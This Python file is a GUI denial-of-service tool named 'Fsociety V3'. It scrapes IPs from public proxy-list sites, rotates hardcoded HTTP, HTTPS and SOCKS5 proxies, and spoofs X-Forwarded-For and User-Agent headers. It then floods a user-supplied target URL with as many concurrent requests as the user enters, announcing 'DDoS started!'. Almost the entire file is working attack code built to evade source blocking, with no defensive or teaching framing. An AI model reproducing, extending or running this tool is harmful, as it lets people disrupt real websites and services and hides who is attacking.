import sys
import requests
import asyncio
import aiohttp
import aiohttp_socks  # Per supportare proxy SOCKS5
import random
import re
import itertools
from PyQt5.QtWidgets import (
    QApplication, QMainWindow, QVBoxLayout, QWidget, QLabel,
    QLineEdit, QPushButton, QMessageBox, QTextEdit
)
from PyQt5.QtGui import QPixmap
from PyQt5.QtCore import QThread, pyqtSignal, Qt
from io import BytesIO

UserAgents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.93 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Safari/605.1.15",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:89.0) Gecko/20100101 Firefox/89.0",
    "Mozilla/5.0 (Linux; Android 11; SM-G981B) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/90.0.4430.210 Mobile Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 14_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.0 Mobile/15E148 Safari/604.1",
]

ip_list_urls = [
    "https://www.us-proxy.org",
    "https://www.socks-proxy.net",
]

proxy_list = {
    "http": [
        "http://123.45.67.89:8080",
        "http://98.76.54.32:3128",
        "http://51.158.68.133:8811",
        "http://167.172.248.53:3128",
        "http://134.209.29.120:3128",
    ],
    "https": [
        "https://104.248.63.17:30588",
        "https://51.158.68.26:8811",
        "https://165.22.254.230:3128",
        "https://68.183.161.98:8080",
        "https://209.97.150.167:8080",
        "https://178.62.193.19:3128",
        "https://157.230.110.14:3128",
    ],
    "socks5": [
        "socks5://149.28.146.109:1080",
        "socks5://159.65.69.186:1080",
        "socks5://206.189.14.200:1080",
        "socks5://142.93.154.141:1080",
        "socks5://159.89.49.217:1080",
    ]
}

def get_random_proxy():
    proxy_type = random.choice(list(proxy_list.keys()))
    proxy = random.choice(proxy_list[proxy_type])

    if proxy_type in ["http", "https"]:
        return {
            "http": proxy if proxy_type == "http" else None,
            "https": proxy if proxy_type == "https" else None
        }
    else:
        return {
            "socks5": proxy
        }

class AttackThread(QThread):
    log_signal = pyqtSignal(str)

    def __init__(self, target_url, num_requests):
        super().__init__()
        self.target_url = target_url
        self.num_requests = num_requests

    async def fetch_ip_addresses(self, url):
        async with aiohttp.ClientSession() as session:
            try:
                async with session.get(url) as response:
                    text = await response.text()
                    ip_addresses = re.findall(r"\b(?:[0-9]{1,3}\.){3}[0-9]{1,3}\b", text)
                    return ip_addresses
            except Exception as e:
                self.log_signal.emit(f"Error fetching IP list from {url}: {e}")
                return []

    async def get_all_ips(self):
        tasks = [self.fetch_ip_addresses(url) for url in ip_list_urls]
        ip_lists = await asyncio.gather(*tasks)
        all_ips = [ip for sublist in ip_lists for ip in sublist]
        return all_ips if all_ips else ["127.0.0.1"]

    async def send_request(self, ip_address):
        proxy_dict = get_random_proxy()
        headers = {
            "User-Agent": random.choice(UserAgents),
            "X-Forwarded-For": ip_address
        }

        try:
            if "socks5" in proxy_dict:
                connector = aiohttp_socks.ProxyConnector.from_url(proxy_dict["socks5"])
                async with aiohttp.ClientSession(connector=connector) as session:
                    async with session.get(self.target_url, headers=headers) as response:
                        self.log_signal.emit(f"Request to {self.target_url} from IP: {ip_address} via proxy {proxy_dict['socks5']} - Status: {response.status}")
            else:
                proxy_url = proxy_dict.get("http") or proxy_dict.get("https")
                async with aiohttp.ClientSession() as session:
                    async with session.get(self.target_url, headers=headers, proxy=proxy_url) as response:
                        self.log_signal.emit(f"Request to {self.target_url} from IP: {ip_address} via proxy {proxy_url} - Status: {response.status}")

        except Exception as e:
            self.log_signal.emit(f"Error sending request from IP: {ip_address} via proxy {proxy_dict} - {e}")

    async def attack(self):
        ip_list = await self.get_all_ips()
        ip_cycle = itertools.cycle(ip_list)

        tasks = [self.send_request(next(ip_cycle)) for _ in range(self.num_requests)]
        await asyncio.gather(*tasks)

    def run(self):
        asyncio.run(self.attack())

class MainWindow(QMainWindow):
    def __init__(self):
        super().__init__()
        self.setWindowTitle("Fsociety V3")
        self.setGeometry(200, 200, 600, 600)
        self.setStyleSheet("background-color: #191919; color: white;")

        central_widget = QWidget()
        self.setCentralWidget(central_widget)

        layout = QVBoxLayout()

        self.log_output = QTextEdit()
        self.log_output.setReadOnly(True)
        self.log_output.setStyleSheet("background-color:#191919; color: red;")
        layout.addWidget(self.log_output)

        self.image_label = QLabel()
        self.image_label.setAlignment(Qt.AlignCenter)
        self.image_label.setStyleSheet("background-color: #191919;")
        layout.addWidget(self.image_label)

        image_url = "https://i.pinimg.com/736x/30/b9/46/30b94658f685ffd183c8c442d2973d30.jpg"
        self.load_image(image_url)

        self.url_label = QLabel("Target URL:")
        self.url_label.setAlignment(Qt.AlignCenter)
        layout.addWidget(self.url_label, alignment=Qt.AlignCenter)

        self.url_input = QLineEdit()
        self.url_input.setFixedWidth(300)
        layout.addWidget(self.url_input, alignment=Qt.AlignCenter)

        self.requests_label = QLabel("Number of Requests:")
        self.requests_label.setAlignment(Qt.AlignCenter)
        layout.addWidget(self.requests_label)

        self.requests_input = QLineEdit()
        self.requests_input.setFixedWidth(300)
        layout.addWidget(self.requests_input, alignment=Qt.AlignCenter)

        self.start_button = QPushButton("Start")
        self.start_button.setFixedWidth(100)
        self.start_button.clicked.connect(self.start_attack)
        self.start_button.setStyleSheet("background-color: grey; color: white;")
        layout.addWidget(self.start_button, alignment=Qt.AlignCenter)

        central_widget.setLayout(layout)

    def log_message(self, message):
        self.log_output.append(message)

    def load_image(self, image_url):
        try:
            response = requests.get(image_url)
            response.raise_for_status()
            pixmap = QPixmap()
            pixmap.loadFromData(BytesIO(response.content).getvalue())
            self.image_label.setPixmap(pixmap.scaled(400, 400, Qt.KeepAspectRatio))
        except Exception as e:
            self.log_message(f"Error loading image: {e}")

    def start_attack(self):
        target_url = self.url_input.text()
        try:
            num_requests = int(self.requests_input.text())
        except ValueError:
            QMessageBox.critical(self, "Fsociety V3", "Number of requests must be an integer.")
            return

        if not target_url or num_requests <= 0:
            QMessageBox.critical(self, "Fsociety V3", "Please provide a valid URL and number of requests.")
            return

        self.log_message("DDoS started.")

        self.attack_thread = AttackThread(target_url, num_requests)
        self.attack_thread.log_signal.connect(self.log_message)
        self.attack_thread.start()
        QMessageBox.information(self, "Fsociety V3", "DDoS started! Check logs.")

app = QApplication(sys.argv)
window = MainWindow()
window.show()
sys.exit(app.exec_())
